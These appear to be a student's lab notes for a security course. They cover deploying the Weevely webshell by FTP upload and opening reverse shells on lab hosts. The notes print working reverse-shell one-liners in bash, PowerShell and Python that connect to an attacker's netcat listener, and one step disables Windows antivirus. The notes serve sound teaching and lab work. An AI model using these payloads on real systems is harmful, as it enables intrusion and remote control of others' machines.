# Class Activity 8.1 - Weevely

* to look at an example of a traditional webshell, we will setup a wireshark capture

* using the php shell from last lab, cat /etc/passwd

<img width="956" height="890" alt="image" src="https://github.com/user-attachments/assets/7dc10d8d-dbe2-4c36-b427-2725fc2f5a46" />

* using this [guide](https://medium.com/@hackmyth24/fixing-weevely-on-kali-linux-python-3-13-complete-guide-d3c76ddd476d), setup weevely on pippin

* from within week8:
```
sudo mkdir /opt/weevely
sudo chown champuser:champuser /opt/weevely
cp -r /usr/share/weevely /opt/weevely/weevely-src
```

```
cd /opt/weevely
python3 -m venv .venv
source .venv/bin/activate
pip install mako pyyaml PySocks python-dateutil telnetlib3 setuptools prettytable
echo "import telnetlib3 as telnetlib" > .venv/lib/python3.13/site-packages/telnetlib.py
sudo nano /usr/local/bin/weevely-fixed
```

* in the file add
```
#!/bin/bash
source /opt/weevely/.venv/bin/activate
python -W ignore /opt/weevely/weevely-src/weevely.py "$@"
```

<img width="564" height="154" alt="image" src="https://github.com/user-attachments/assets/30625c2c-3332-4f2e-b640-c4ec68e4ce12" />

```
sudo chmod +x /usr/local/bin/weevely-fixed
```

* create an agent

```
weevely generate 1Tookie nydia.php
```

* from FTP like the previous lab

* connect using 

```
ftp 10.0.5.25
```

* check working local directory

<img width="117" height="57" alt="image" src="https://github.com/user-attachments/assets/2f0a3db2-f3a3-4b24-85b9-09506a7a770b" />

* transfer the file

`put nydia.php /upload/nydia.php`

<img width="479" height="125" alt="image" src="https://github.com/user-attachments/assets/06c179d7-efd8-4f8b-bd2e-a8c0f4bbf400" />

* from command prompt

```
weevely-fixed http://10.0.5.25/upload/nydia.php 1Tookie
```

* then `whoami` and `id`

<img width="570" height="278" alt="image" src="https://github.com/user-attachments/assets/eb8a8346-8b2a-406d-aeb1-5c4ca9665591" />


* start a wireshark capture and cat /etc/passwd on weevely

<img width="834" height="512" alt="image" src="https://github.com/user-attachments/assets/f5c7d5ad-3cdd-49d0-8c69-518418c68ae8" />


# Class Activity 8.2 - Reverse Web Shells

* Bash Reverse Shell on Linux
    * Login to sec335-rocky(10.0.17.200) from kali using ssh and your cyber.local credentials.
    * Determine your IP address for your kali vm's eth0

```
ip a
```

10.0.17.31

   * On Kali, Create a nc listener on 4449/tcp

```
nc -nlvp 4449
```

   * On Rocky Use a native bash reverse shell to connect back to your listener

```
/bin/bash -i >& /dev/tcp/10.0.17.31/4449 0>&1
```

* Interact with sec335-rocky over your kali nc session.

* start a wireshark capture and do a couple commands

<img width="818" height="323" alt="image" src="https://github.com/user-attachments/assets/08e60cf7-61bb-468e-b6c6-c550ec7f3157" />

***

* now for on pippin...

* start a listening session on kali

```
nc -nlvp 4449
```

* on the php file from previous assignments 

```
/bin/bash -i >& /dev/tcp/10.0.17.31/4449 0>&1
```

* it will connect and you can do commands!

<img width="715" height="677" alt="image" src="https://github.com/user-attachments/assets/9bb592fb-b99c-42e1-9e2a-f82e0e258e9d" />

***

* Windows Powershell Reverse Shell


* in the windows command prompt

```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient(‘10.0.17.31’,4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
 * it will be blocked

* turn off windows virus and threat protection

<img width="803" height="632" alt="image" src="https://github.com/user-attachments/assets/eeeadca4-4d3b-4137-b3ba-234ad57f825f" />

* start a listening session on 4449 on kali

```
nc -nlvp 4449
```
* then on windows do:

```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.31',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```


<img width="1065" height="566" alt="image" src="https://github.com/user-attachments/assets/95e3f779-50e0-48f7-916f-8d1c208ba437" />

***

* Reverse Shell Against a Linux Target

* start a listening session on 4449 on kali

```
nc -nlvp 4449
```

* ssh into peregrin.took

```
ssh peregrin.took@10.0.5.21
```

* get to the correct place

```
cd /var/www/html
```

* run the connect command

```
python3 -c 'socket=__import__("socket");os=__import__("os");pty=__import__("pty");s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.31",4449));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("/bin/sh")'
```

<img width="1213" height="163" alt="image" src="https://github.com/user-attachments/assets/da326b35-c537-4fd7-a6a9-e116a5c6edee" />




